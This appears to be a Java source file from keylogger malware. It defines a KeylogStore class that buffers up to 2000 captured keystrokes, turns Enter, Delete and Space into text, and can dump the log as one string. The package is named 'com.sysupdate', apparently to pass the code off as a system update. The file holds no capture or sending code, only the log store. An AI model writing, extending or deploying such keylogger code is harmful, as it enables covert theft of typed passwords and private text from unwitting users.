package com.sysupdate;

import java.util.concurrent.ConcurrentLinkedQueue;

public class KeylogStore {
    private static final int MAX = 2000;
    private final ConcurrentLinkedQueue<String> buffer = new ConcurrentLinkedQueue<>();

    public void add(String key) {
        if (key == null || key.isEmpty()) return;
        if (key.length() == 1) buffer.add(key);
        else if (key.equals("ENTER")) buffer.add("\n");
        else if (key.equals("DEL")) buffer.add("<DEL>");
        else if (key.equals("SPACE")) buffer.add(" ");
        while (buffer.size() > MAX) buffer.poll();
    }

    public String dump() {
        StringBuilder sb = new StringBuilder();
        for (String s : buffer) sb.append(s);
        return sb.toString();
    }

    public void clear() { buffer.clear(); }
}
